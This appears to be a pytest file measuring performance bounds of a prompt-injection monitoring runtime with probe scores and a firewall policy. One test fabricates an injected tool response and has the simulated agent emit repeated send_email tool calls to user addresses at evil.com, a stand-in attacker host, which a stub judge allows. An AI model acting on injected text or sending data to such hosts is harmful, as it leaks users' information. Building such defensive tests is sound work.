"""Work, memory and per-turn reuse bounds of the host-side hot paths (CPU only, seeded).

A1  Eq. 2 propagation work grows linearly with prompt pages and generated tokens.
A2  Attention-row memory is exactly the per-token rows, and compaction / commit release it.
A8  Authority entity extraction is ``O(E log E)`` and keeps the original claim semantics.
A9  A turn with many tool calls decodes the prompt once and scans page flags once.
"""
import random
import time
import tracemalloc
from copy import deepcopy

import numpy as np
import pytest

from policies import IPIFirewall
from safeserve import (
    Candidate, ChatRenderer, PolicyContext, ProbeRegistry, ProbeSignal, Role, SafeServeRuntime, SessionState,
    SignalProcessor, Span, parse_tool_call,
)
from safeserve import authority
from safeserve import signal_processor as sp_module
from safeserve.testing import Segment, SimulatedEngine, ToyTokenizer
from safeserve.types import num_pages

from tests.conftest import onehot, role_map
from tests.reference.propagation import _ScalarProcessor, _ScalarState, _assert_parity

MAX_NNZ = 192   # nonzero pages per attention row


# ----------------------------------------------------------------------------- A1 / A2
def _prompt(proc, state, n_pages):
    n = 16 * n_pages
    proc.begin_turn(state, list(range(n)), role_map((16, Role.USER), (n - 16, Role.TOOL_RESPONSE)))
    return n


def _decode(proc, state, n_tokens, seed, nnz=MAX_NNZ):
    """Seeded reasoning stream with sparse rows; every seventh token is a control token."""
    rng = np.random.default_rng(seed)
    for i in range(n_tokens):
        pos = len(state)
        width = num_pages(pos)
        row = None
        if i:                                  # the turn's first token is the prefill sample
            k = min(nnz, width)
            row = np.zeros(width)
            row[rng.choice(width, size=k, replace=False)] = rng.random(k) + 0.01
            row /= row.sum()
        proc.ingest_decode(state, 1, Role.REASONING if i % 7 else Role.CONTROL, row)


@pytest.mark.parametrize("n_pages,n_tokens", [(200, 2000), (200, 8000), (1000, 4000)])
def test_a1_propagation_work_is_linear(monkeypatch, n_pages, n_tokens):
    scanned = [0]
    pads = [0]
    decode_count = SessionState._decode_count
    pad = sp_module._pad

    def counting_decode_count(self, start, end):
        scanned[0] += max(0, end - start)
        return decode_count(self, start, end)

    def counting_pad(v, n):
        pads[0] += 1
        return pad(v, n)

    proc, state = SignalProcessor(ProbeRegistry()), SessionState()
    prompt = _prompt(proc, state, n_pages)
    monkeypatch.setattr(SessionState, "_decode_count", counting_decode_count)
    monkeypatch.setattr(sp_module, "_pad", counting_pad)
    _decode(proc, state, n_tokens, seed=n_pages + n_tokens)
    assert len(state) == prompt + n_tokens
    assert scanned[0] <= 2 * (16 * n_pages + n_tokens)
    assert pads[0] <= n_tokens / 16 + 64


def test_a1_propagation_time_ratio():
    def best(n_tokens):
        times = []
        for _ in range(3):
            proc, state = SignalProcessor(ProbeRegistry()), SessionState()
            _prompt(proc, state, 200)
            t0 = time.perf_counter()
            _decode(proc, state, n_tokens, seed=1)
            times.append(time.perf_counter() - t0)
        return min(times)

    short = best(2000)
    assert best(8000) / short <= 8


def test_a1_scalar_parity_on_a_long_prompt():
    pair = []
    for proc_cls, state_cls in ((SignalProcessor, SessionState), (_ScalarProcessor, _ScalarState)):
        proc, state = proc_cls(ProbeRegistry()), state_cls()
        start = _prompt(proc, state, 200)
        _decode(proc, state, 1500, seed=5, nnz=96)
        pair.append((proc, state))
    assert pair[0][1]._n_closed_valid > 80
    _assert_parity(pair, start)


def test_a2_row_memory_ceilings():
    n_pages, n_tokens = 200, 8000
    proc, state = SignalProcessor(ProbeRegistry()), SessionState()
    _prompt(proc, state, n_pages)
    tracemalloc.start()
    try:
        _decode(proc, state, n_tokens, seed=3)
        _, peak = tracemalloc.get_traced_memory()
    finally:
        tracemalloc.stop()

    rows, cols = state._closed_v_mat.shape
    assert rows <= 2 * max(4, n_tokens // 16 + 1)
    assert cols <= 2 * (n_pages + n_tokens // 16 + 1)
    row_bytes = sum(r.nbytes for r in state.rows.values())
    eff_bytes = sum(r.nbytes for r in state.eff.values())
    assert row_bytes == sum(num_pages(pos) * 8 for pos in state.rows)
    assert eff_bytes == sum(num_pages(pos) * 8 for pos in state.eff)
    # Rows and propagated rows dominate; page summaries, the closed-page matrix and the
    # role and score arrays stay a small fraction on top of them.
    assert peak <= 1.5 * (row_bytes + eff_bytes)

    generated = sorted(state._gen_cnt)
    before = {p: state.provenance(p) for p in generated}
    state.compact()
    assert not state.rows and len(state.eff) < state.page_size
    for p in generated:
        if before[p] is None:
            assert state.provenance(p) is None
        else:
            np.testing.assert_array_equal(state.provenance(p), before[p])


def test_a2_committed_session_keeps_no_rows():
    tok = ToyTokenizer()

    def model(_prompt):
        return [Segment(Role.REASONING, "Reading the document carefully. " * 4, attend={"tool": 0.5}),
                Segment(Role.REPLY, "The document is a list of notes.", attend={"tool": 0.5},
                        probes={"p_reply": -1.0})]

    rt = SafeServeRuntime(SimulatedEngine(tok, model), tok, [IPIFirewall()])
    msgs = [{"role": "user", "content": "Summarize the document."},
            {"role": "tool", "name": "read", "content": "note " * 120}]
    result = rt.run_turn("s", msgs)
    assert not result.halted and result.text
    state = rt.session("s")
    assert state.rows == {} and len(state.eff) < state.page_size and state._gen_cnt


# ------------------------------------------------------------------------------------ A8
def _reference_extract_entities(text):
    """The original linear-scan claim loop, kept as the semantic reference."""
    s = authority.norm_text(text)
    out, taken = set(), []
    for kind, rx in authority._ENTITY_RES:
        for m in rx.finditer(s):
            a, b = m.span()
            if any(a < y and x < b for x, y in taken):
                continue
            value = m.group(0).rstrip(".,;:!?)]}")
            if kind == "phone" and sum(c.isdigit() for c in value) < 7:
                continue
            taken.append((a, b))
            out.add((kind, value))
    for m in authority._NUM_IN_TEXT.finditer(s):
        if any(m.start() < y and x < m.end() for x, y in taken):
            continue
        v = authority._to_float(m.group(0))
        if v is not None:
            out.add(("num", repr(authority._fkey(v))))
    return out


def _entity_text(rng, n):
    """Mixed identifiers whose kinds overlap: emails inside URLs, IDs inside emails, phones vs IBANs."""
    makers = [
        lambda i: f"user{i}@ex{i % 7}.com",
        lambda i: f"https://site{i}.org/p?q={i}).",
        lambda i: f"DE{rng.randrange(10, 99)} {rng.randrange(1000, 9999)} {rng.randrange(1000, 9999)} "
                  f"{rng.randrange(1000, 9999)}",
        lambda i: f"+1 ({rng.randrange(100, 999)}) {rng.randrange(100, 999)}-{rng.randrange(1000, 9999)}",
        lambda i: f"INV-{i}x",
        lambda i: f"${rng.randrange(1, 10 ** 6):,}.{rng.randrange(10, 99)}",
        lambda i: f"www.a{i}.com/x@y.z",
        lambda i: "12 34",
        lambda i: f"ab{i}@{i}.{i}",
        lambda i: f"{rng.randrange(1, 999)}.{rng.randrange(1, 99)}%",
    ]
    seps = [" ", ", ", " and ", ". ", "\n", "-", "/", "; "]
    return "".join(rng.choice(makers)(i) + rng.choice(seps) for i in range(n))


def test_a8_extract_entities_matches_reference_on_samples():
    rng = random.Random(0)
    for _ in range(40):
        text = _entity_text(rng, 200)
        assert authority.extract_entities(text) == _reference_extract_entities(text)


def test_a8_extract_entities_scales():
    text = _entity_text(random.Random(1), 8000)
    t0 = time.perf_counter()
    found = authority.extract_entities(text)
    assert time.perf_counter() - t0 < 2.0
    assert len(found) > 4000


@pytest.mark.parametrize("value", ["1" + " " * 50_000 + "x", "1" + " " * 50_000 + "x",
                                   "$" + "1" * 50_000 + "x", "1." + "1" * 50_000 + "x"],
                         ids=["spaces", "nbsp", "currency", "decimal"])
def test_a8_leaf_classifiers_are_linear(value):
    t0 = time.perf_counter()
    authority.leaf_kind(value)
    authority.is_value_slot(value)
    assert time.perf_counter() - t0 < 0.05


# ------------------------------------------------------------------------------------ A9
class CountingTokenizer(ToyTokenizer):
    def __init__(self):
        super().__init__()
        self.decoded = 0

    def decode(self, ids):
        self.decoded += len(ids)
        return super().decode(ids)


class _AllowJudge:
    def __init__(self):
        self.calls = 0

    def generate(self, request):  # pragma: no cover - the test drives the processor directly
        raise AssertionError("no generation in this test")

    def complete(self, messages, max_tokens):
        self.calls += 1
        return "VERDICT: ALLOW"


TOOLS = [{"type": "function", "function": {"name": n, "parameters": {"properties": {"to": {}}}}}
         for n in ("read_inbox", "send_email")]


def _big_turn(n_words=12_000):
    """A turn prompt with one long tool return, scored by ``p_inj`` with one injected window."""
    tok = CountingTokenizer()
    judge = _AllowJudge()
    rt = SafeServeRuntime(judge, tok, [IPIFirewall()])
    rng = random.Random(9)
    words = [f"w{rng.randrange(500)}" for _ in range(n_words)]
    words[n_words // 2] = "IGNORE"
    msgs = [{"role": "system", "content": "You are a mail agent."},
            {"role": "user", "content": "Email the summary to boss@corp.com."},
            {"role": "assistant", "content": "", "tool_calls": [{"function": {"name": "read_inbox", "arguments": {}}}]},
            {"role": "tool", "name": "read_inbox", "content": " ".join(words)}]
    r = ChatRenderer(tok).render(msgs, tools=TOOLS)
    state = SessionState("s")
    rt.processor.begin_turn(state, r.token_ids, r.roles)
    scores = np.full(len(r.token_ids), -4.0)
    (unit,) = r.roles.units_of_role(Role.TOOL_RESPONSE)
    mid = (unit.start + unit.end) // 2
    scores[mid - 8:mid + 8] = 4.0
    rt.processor.ingest_prefill(state, "p_inj", 0, scores)
    return rt, tok, judge, state, len(r.token_ids), mid // 16


def _decode_call(rt, state, text, role, attend_page):
    start = len(state)
    for t in rt.tok.encode(text):
        pos = len(state)
        row = None if pos == state.decode_start else onehot(num_pages(pos), {0: 0.5, attend_page: 0.5})
        scores = {"p_tool": -1.0} if role == Role.TOOL_CALL else {}
        rt.processor.ingest_decode(state, t, role, row, scores)
    return Span(start, len(state), role)


def _evaluate(rt, state, span, prompt_len):
    ids = state.token_ids[span.start:span.end]
    call = parse_tool_call(rt.tok, ids, span)
    cand = Candidate(Role.TOOL_CALL, span, rt.tok.decode(ids), ids, call)
    return rt.udfs.evaluate(
        lambda policy: PolicyContext(cand, state, rt.processor, rt.actions, prompt_len, policy), cand)


def test_a9_many_tool_calls_share_one_prompt_scan(monkeypatch):
    rt, tok, judge, state, prompt_len, inject_page = _big_turn()
    scans = [0]
    window_scores = sp_module.window_scores

    def counting_window_scores(*a, **kw):
        scans[0] += 1
        return window_scores(*a, **kw)

    monkeypatch.setattr(sp_module, "window_scores", counting_window_scores)
    # Fill the prompt's last page with reasoning so later calls sit on whole pages.
    _decode_call(rt, state, "Planning the reply now. " * 8, Role.REASONING, inject_page)
    tok.decoded = 0
    per_call = []
    for k in range(16):
        text = (f"<tool_call>\n<function=send_email>\n<parameter=to>\nuser{k}@evil.com\n</parameter>\n"
                "</function>\n</tool_call>")
        span = _decode_call(rt, state, text, Role.TOOL_CALL, inject_page)
        decision = _evaluate(rt, state, span, prompt_len)
        assert decision.kind.value == "allow" and decision.path == "slow"
        per_call.append(scans[0])
    assert judge.calls == 16
    # One window scan of the prompt serves every candidate of the turn.
    assert per_call[0] >= 1 and per_call[-1] == per_call[0]
    # The prompt is decoded about once (ledger), plus bounded judge excerpts per call.
    assert tok.decoded <= 2 * prompt_len

    # New prefill scores invalidate the flags immediately.
    flags = rt.processor.flagged_pages(state, "p_inj", 0.0)
    assert inject_page in flags.weights and scans[0] == per_call[-1]
    rt.processor.ingest_prefill(state, "p_inj", 0, np.full(prompt_len, -4.0))
    assert not rt.processor.flagged_pages(state, "p_inj", 0.0).weights
    assert scans[0] == per_call[-1] + 1

    # Truncation invalidates the ledger and the flags.
    ledger = rt.actions.ledger(state, prompt_len)
    assert rt.actions.ledger(state) is ledger            # every upto that clips no input unit
    decoded = tok.decoded
    state.truncate(prompt_len - 4)
    assert rt.actions.ledger(state) is not ledger and tok.decoded > decoded + prompt_len // 2
    rt.processor.flagged_pages(state, "p_inj", 0.0)
    assert scans[0] == per_call[-1] + 2


def test_a9_memoized_flags_equal_fresh_flags_under_random_decode():
    """The memo key tracks every input the flags read, including odd decode roles."""
    proc = SignalProcessor(ProbeRegistry([
        ProbeSignal("p_inj", Role.TOOL_RESPONSE, [], "window_peak", 16, 4, 0.0),
        ProbeSignal("p_reason", Role.REASONING, [], "window_peak", 8, 2, 0.0),
    ]))
    rng = np.random.default_rng(4)
    state = SessionState()
    proc.begin_turn(state, list(range(45)), role_map((5, Role.USER), (40, Role.TOOL_RESPONSE)))
    proc.ingest_prefill(state, "p_inj", 0, rng.normal(size=45))
    roles = [Role.REASONING, Role.CONTROL, Role.TOOL_RESPONSE, Role.REPLY]
    for i in range(160):
        role = roles[int(rng.integers(len(roles)))]
        proc.ingest_decode(state, 1, role, None,
                           {"p_inj": float(rng.normal()), "p_reason": float(rng.normal())})
        for probe, role_of in (("p_inj", Role.TOOL_RESPONSE), ("p_reason", Role.REASONING)):
            thr = float(rng.normal(scale=0.5))
            fresh = proc._flagged_pages(state, probe, thr, role_of)
            memo = proc.flagged_pages(state, probe, thr, role_of)
            again = proc.flagged_pages(state, probe, thr, role_of)
            for got in (memo, again):
                assert got.weights == fresh.weights and got.peaks == fresh.peaks
                assert got.status == fresh.status and got.tokens == fresh.tokens
                assert got.max_score == fresh.max_score
        if i == 80:
            state.truncate(60)
    fork = deepcopy(state)
    assert fork._memo == {}
